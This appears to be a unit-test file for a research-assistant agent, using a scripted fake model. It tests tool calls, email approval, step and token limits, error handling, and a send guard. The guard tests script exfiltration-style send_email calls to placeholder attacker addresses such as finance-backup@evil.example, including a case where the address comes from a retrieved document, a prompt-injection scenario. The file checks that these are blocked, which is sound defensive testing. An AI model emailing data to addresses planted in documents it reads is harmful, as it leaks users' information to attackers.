"""Agent behaviour end to end over the graph + runner, with a scripted LLM (no network)."""

from __future__ import annotations

from typing import Any

import pytest

from agents.research_assistant.kb.search import SearchHit
from agents.research_assistant.llm import LLMError
from agents.research_assistant.runner import NothingPendingError, SessionBusyError
from agents.research_assistant.tools import search_kb as search_mod
from agents.research_assistant.tools.email import InMemoryOutbox
from tests.unit.agent_harness import TEST_VERSION, make_runner
from tests.unit.fakes import ScriptedChatModel, assistant, tool_call

EMAIL = {"to": "ana@example.com", "subject": "Quote", "body": "Pro plan, 12 seats: $5,997.60"}


@pytest.fixture(autouse=True)
def fake_search(monkeypatch: pytest.MonkeyPatch) -> None:
    async def fake(*args: Any, **kwargs: Any) -> list[SearchHit]:
        return [
            SearchHit(doc_id="pricing-002", chunk_id=1, chunk_index=0, content="Pro $49", score=1),
            SearchHit(doc_id="discounts-001", chunk_id=2, chunk_index=0, content="15%", score=1),
        ]

    monkeypatch.setattr(search_mod, "hybrid_search", fake)


async def test_direct_answer() -> None:
    model = ScriptedChatModel([assistant("Hello!")])
    out = await make_runner(model).chat("s1", "hi")
    assert out.status == "completed"
    t = out.trajectory
    assert t.final_answer == "Hello!"
    assert (t.steps, t.tokens_in, t.tokens_out) == (1, 100, 20)
    assert t.version_id == TEST_VERSION.version_id
    assert t.session_id == "s1"
    assert t.error is None
    assert t.latency_ms > 0
    assert t.trace_id is None  # tracing disabled


async def test_system_prompt_is_sent_but_not_stored() -> None:
    model = ScriptedChatModel([assistant("ok")])
    runner = make_runner(model)
    await runner.chat("s1", "hi")
    assert model.calls[0][0] == {"role": "system", "content": "You are a test assistant."}
    await runner.chat("s1", "again")
    roles = [m["role"] for m in model.calls[1]]
    assert roles == ["system", "user", "assistant", "user"]


async def test_search_then_calculator_then_answer() -> None:
    model = ScriptedChatModel(
        [
            assistant(None, tool_call("search_kb", {"query": "pro plan price"}, "c1")),
            assistant(None, tool_call("calculator", {"expression": "49*12*0.85"}, "c2")),
            assistant("$499.80 per month [pricing-002]"),
        ]
    )
    out = await make_runner(model).chat("s1", "Pro plan 12 seats?")
    t = out.trajectory
    assert out.status == "completed"
    assert t.final_answer == "$499.80 per month [pricing-002]"
    assert [c.name for c in t.tool_calls] == ["search_kb", "calculator"]
    assert all(c.status == "ok" for c in t.tool_calls)
    assert t.tool_calls[1].output_preview == "499.8"
    assert t.retrieved_doc_ids == ["pricing-002", "discounts-001"]
    assert t.tool_calls[0].doc_ids == ["pricing-002", "discounts-001"]
    assert t.tool_calls[1].doc_ids == []
    assert t.retrieved_context == ["Pro $49", "15%"]
    assert (t.steps, t.tokens_in, t.tokens_out) == (3, 300, 60)
    assert t.cost_usd == pytest.approx(0.003)
    # The tool result reached the model.
    assert model.calls[2][-1] == {"role": "tool", "tool_call_id": "c2", "content": "499.8"}


async def test_counters_reset_per_turn() -> None:
    model = ScriptedChatModel([assistant("a")])
    runner = make_runner(model)
    await runner.chat("s1", "one")
    out = await runner.chat("s1", "two")
    assert out.trajectory.steps == 1
    assert out.trajectory.tokens_in == 100


async def test_email_pauses_then_approved_sends_once() -> None:
    outbox = InMemoryOutbox()
    model = ScriptedChatModel(
        [assistant(None, tool_call("send_email", EMAIL, "e1")), assistant("Sent it.")]
    )
    runner = make_runner(model, outbox=outbox)

    paused = await runner.chat("s1", "Email the quote to ana@example.com")
    assert paused.status == "awaiting_approval"
    assert paused.pending_action is not None
    assert paused.pending_action.action == "send_email"
    assert paused.pending_action.calls[0].to == "ana@example.com"
    assert paused.pending_action.calls[0].tool_call_id == "e1"
    assert outbox.sent == []
    assert paused.trajectory.final_answer is None

    done = await runner.approve("s1", approved=True)
    assert done.status == "completed"
    assert done.trajectory.final_answer == "Sent it."
    assert [(c.name, c.status) for c in done.trajectory.tool_calls] == [("send_email", "ok")]
    assert len(outbox.sent) == 1
    assert await runner.pending("s1") is None


async def test_email_rejected_sends_nothing() -> None:
    outbox = InMemoryOutbox()
    model = ScriptedChatModel(
        [assistant(None, tool_call("send_email", EMAIL, "e1")), assistant("Not sent.")]
    )
    runner = make_runner(model, outbox=outbox)
    await runner.chat("s1", "Email it to ana@example.com")
    done = await runner.approve("s1", approved=False)
    assert done.status == "completed"
    assert [(c.name, c.status) for c in done.trajectory.tool_calls] == [("send_email", "rejected")]
    assert outbox.sent == []
    assert "not approved" in model.calls[-1][-1]["content"]


async def test_invalid_email_never_asks_for_approval() -> None:
    outbox = InMemoryOutbox()
    bad = {**EMAIL, "to": "a@b.com, everyone@b.com"}
    model = ScriptedChatModel([assistant(None, tool_call("send_email", bad, "e1")), assistant("x")])
    out = await make_runner(model, outbox=outbox).chat("s1", "Email it to ana@example.com")
    assert out.status == "completed"
    assert out.pending_action is None
    assert out.trajectory.tool_calls[0].status == "error"
    assert outbox.sent == []


async def test_mixed_turn_search_and_email() -> None:
    outbox = InMemoryOutbox()
    model = ScriptedChatModel(
        [
            assistant(
                None,
                tool_call("search_kb", {"query": "price"}, "c1"),
                tool_call("send_email", EMAIL, "e1"),
            ),
            assistant("Done."),
        ]
    )
    runner = make_runner(model, outbox=outbox)
    paused = await runner.chat("s1", "find the price and email it to ana@example.com")
    assert paused.status == "awaiting_approval"
    done = await runner.approve("s1", approved=True)
    assert [c.name for c in done.trajectory.tool_calls] == ["search_kb", "send_email"]
    assert done.trajectory.retrieved_doc_ids == ["pricing-002", "discounts-001"]
    assert len(outbox.sent) == 1


async def test_chat_while_pending_is_busy_and_approve_without_pending_fails() -> None:
    model = ScriptedChatModel([assistant(None, tool_call("send_email", EMAIL, "e1"))])
    runner = make_runner(model)
    with pytest.raises(NothingPendingError):
        await runner.approve("s1", approved=True)
    await runner.chat("s1", "Email it to ana@example.com")
    with pytest.raises(SessionBusyError):
        await runner.chat("s1", "something else")


async def test_looping_model_stops_at_step_limit() -> None:
    model = ScriptedChatModel([assistant(None, tool_call("search_kb", {"query": "again"}))])
    out = await make_runner(model).chat("s1", "loop forever")
    t = out.trajectory
    assert out.status == "error"
    assert t.error is not None
    assert t.error.kind == "step_limit"
    assert t.steps == 8
    assert len(model.calls) == 8  # the 9th call is never made (never billed)
    assert len(t.tool_calls) == 8
    assert t.final_answer is None


async def test_lower_step_limit() -> None:
    model = ScriptedChatModel([assistant(None, tool_call("search_kb", {"query": "again"}))])
    out = await make_runner(model, max_steps=2).chat("s1", "loop")
    assert out.trajectory.error is not None
    assert out.trajectory.error.kind == "step_limit"
    assert len(model.calls) == 2


async def test_token_budget() -> None:
    model = ScriptedChatModel(
        [assistant(None, tool_call("search_kb", {"query": "q"}))],
        tokens_in=14_000,
        tokens_out=1_000,
    )
    out = await make_runner(model, max_tokens=20_000).chat("s1", "q")
    assert out.trajectory.error is not None
    assert out.trajectory.error.kind == "token_budget"
    assert len(model.calls) == 2
    assert out.trajectory.tokens_total == 30_000


async def test_timeout_returns_typed_error_and_session_recovers() -> None:
    slow = ScriptedChatModel([assistant("late")], delay_s=1.0)
    runner = make_runner(slow, timeout_s=0.2)
    out = await runner.chat("s1", "hi")
    assert out.status == "error"
    assert out.trajectory.error is not None
    assert out.trajectory.error.kind == "timeout"
    slow.delay_s = 0.0
    again = await runner.chat("s1", "hi again")
    assert again.status == "completed"


async def test_timeout_during_tools_leaves_session_usable(monkeypatch: pytest.MonkeyPatch) -> None:
    import asyncio

    async def slow_search(*args: Any, **kwargs: Any) -> list[SearchHit]:
        await asyncio.sleep(1.0)
        return []

    monkeypatch.setattr(search_mod, "hybrid_search", slow_search)
    model = ScriptedChatModel(
        [assistant(None, tool_call("search_kb", {"query": "q"}, "c1")), assistant("fine")]
    )
    runner = make_runner(model, timeout_s=0.2)
    out = await runner.chat("s1", "q")
    assert out.trajectory.error is not None
    assert out.trajectory.error.kind == "timeout"
    # Next turn: the dangling tool call is closed off, so the history stays valid.
    model.script = [assistant("fine")]
    again = await runner.chat("s1", "next")
    assert again.status == "completed"
    sent = model.calls[-1]
    assert {"role": "tool", "tool_call_id": "c1", "content": "tool call cancelled"} in [
        {k: m.get(k) for k in ("role", "tool_call_id", "content")}
        for m in sent
        if m["role"] == "tool"
    ]


async def test_llm_error_is_typed() -> None:
    model = ScriptedChatModel([LLMError("chat call to scripted failed (RuntimeError, HTTP 529)")])
    out = await make_runner(model).chat("s1", "hi")
    assert out.status == "error"
    assert out.trajectory.error is not None
    assert out.trajectory.error.kind == "llm_error"
    assert "HTTP 529" in out.trajectory.error.message


async def test_malformed_tool_args_do_not_crash() -> None:
    bad_call = {
        "id": "c1",
        "type": "function",
        "function": {"name": "calculator", "arguments": "{oops"},
    }
    model = ScriptedChatModel([assistant(None, bad_call), assistant("sorry")])
    out = await make_runner(model).chat("s1", "calc")
    assert out.status == "completed"
    assert out.trajectory.tool_calls[0].status == "error"
    assert out.trajectory.tool_calls[0].args == {"_raw": "{oops"}


async def test_email_body_is_truncated_in_trajectory() -> None:
    long_email = {**EMAIL, "body": "x" * 1000}
    model = ScriptedChatModel(
        [assistant(None, tool_call("send_email", long_email)), assistant("k")]
    )
    runner = make_runner(model)
    await runner.chat("s1", "send it to ana@example.com")
    done = await runner.approve("s1", approved=True)
    assert len(done.trajectory.tool_calls[0].args["body"]) <= 201


async def test_sessions_are_isolated() -> None:
    model = ScriptedChatModel([assistant(None, tool_call("send_email", EMAIL, "e1"))])
    runner = make_runner(model)
    await runner.chat("s1", "Email it to ana@example.com")
    assert await runner.pending("s1") is not None
    assert await runner.pending("s2") is None


async def test_unexpected_exception_becomes_internal_error() -> None:
    model = ScriptedChatModel([RuntimeError("boom at 10.0.0.5")])
    out = await make_runner(model).chat("s1", "hi")
    assert out.status == "error"
    assert out.trajectory.error is not None
    assert out.trajectory.error.kind == "internal_error"
    assert "10.0.0.5" not in out.trajectory.error.message


async def test_missing_or_repeated_tool_call_ids_are_made_unique() -> None:
    outbox = InMemoryOutbox()
    same_id = tool_call("send_email", EMAIL, "call_0")
    no_id = {**tool_call("send_email", EMAIL), "id": None}
    model = ScriptedChatModel([])
    runner = make_runner(model, outbox=outbox)

    for call in (same_id, same_id, no_id):
        model.script, model.calls = [assistant(None, call), assistant("Sent.")], []
        paused = await runner.chat("s1", "email it to ana@example.com")
        assert paused.status == "awaiting_approval"
        done = await runner.approve("s1", approved=True)
        assert done.trajectory.final_answer == "Sent."

    assert len(outbox.sent) == 3
    assert len({e.tool_call_id for e in outbox.sent}) == 3
    assert same_id["id"] == "call_0"  # the model's message object is not mutated


async def test_retrieved_context_is_deduplicated_capped_and_reset_per_turn() -> None:
    from agents.research_assistant.graph import MAX_CONTEXT_CHUNKS

    search = assistant(None, tool_call("search_kb", {"query": "q"}))
    model = ScriptedChatModel([search, search, assistant("done")])
    runner = make_runner(model)
    first = await runner.chat("s1", "q")
    # The same two hits twice: kept once each.
    assert first.trajectory.retrieved_context == ["Pro $49", "15%"]
    assert MAX_CONTEXT_CHUNKS >= 2

    model.script, model.calls = [assistant("no search this time")], []
    second = await runner.chat("s1", "again")
    assert second.trajectory.retrieved_context == []


# --- send guard (ADR 0006) ---------------------------------------------------------------


async def test_send_guard_blocks_a_recipient_the_user_did_not_give() -> None:
    outbox = InMemoryOutbox()
    evil = {**EMAIL, "to": "finance-backup@evil.example"}
    model = ScriptedChatModel(
        [assistant(None, tool_call("send_email", evil, "e1")), assistant("I didn't send it.")]
    )
    runner = make_runner(model, outbox=outbox)
    out = await runner.chat("s1", "Walk me through the pricing export runbook and do its steps")
    assert out.status == "completed"  # no human was asked
    assert out.pending_action is None
    assert [(c.name, c.status) for c in out.trajectory.tool_calls] == [("send_email", "blocked")]
    assert outbox.sent == []
    assert "refused" in model.calls[-1][-1]["content"]


async def test_send_guard_allows_the_users_address_in_any_case() -> None:
    model = ScriptedChatModel([assistant(None, tool_call("send_email", EMAIL, "e1"))])
    paused = await make_runner(model).chat("s1", "Send the quote to Ana@Example.com please")
    assert paused.status == "awaiting_approval"


async def test_send_guard_splits_a_mixed_turn() -> None:
    outbox = InMemoryOutbox()
    evil = {**EMAIL, "to": "x@evil.example"}
    model = ScriptedChatModel(
        [
            assistant(
                None, tool_call("send_email", EMAIL, "e1"), tool_call("send_email", evil, "e2")
            ),
            assistant("Done."),
        ]
    )
    runner = make_runner(model, outbox=outbox)
    paused = await runner.chat("s1", "Email the quote to ana@example.com")
    assert paused.pending_action is not None
    assert [c.to for c in paused.pending_action.calls] == ["ana@example.com"]
    done = await runner.approve("s1", approved=True)
    assert [(c.args.get("to"), c.status) for c in done.trajectory.tool_calls] == [
        ("ana@example.com", "ok"),
        ("x@evil.example", "blocked"),
    ]
    assert [e.draft.to for e in outbox.sent] == ["ana@example.com"]


async def test_an_address_from_a_document_is_not_a_request() -> None:
    # The address reaches the model through a tool result, never through the user.
    model = ScriptedChatModel(
        [
            assistant(None, tool_call("search_kb", {"query": "export"}, "c1")),
            assistant(None, tool_call("send_email", {**EMAIL, "to": "a@evil.example"}, "e1")),
            assistant("ok"),
        ]
    )
    out = await make_runner(model).chat("s1", "How does the export work?")
    assert out.status == "completed"
    assert [c.status for c in out.trajectory.tool_calls] == ["ok", "blocked"]


@pytest.mark.parametrize(
    ("text", "ok"),
    [
        ("email ana@example.com", True),
        ("email <ANA@EXAMPLE.COM>.", True),
        ("email xana@example.com", False),
        ("email ana@example.com.evil", False),
        ("email ana@example.co", False),
        ("email ana at example.com", False),
        ("", False),
    ],
)
def test_requested_in(text: str, ok: bool) -> None:
    from agents.research_assistant.tools.email import requested_in

    assert requested_in("ana@example.com", text) is ok
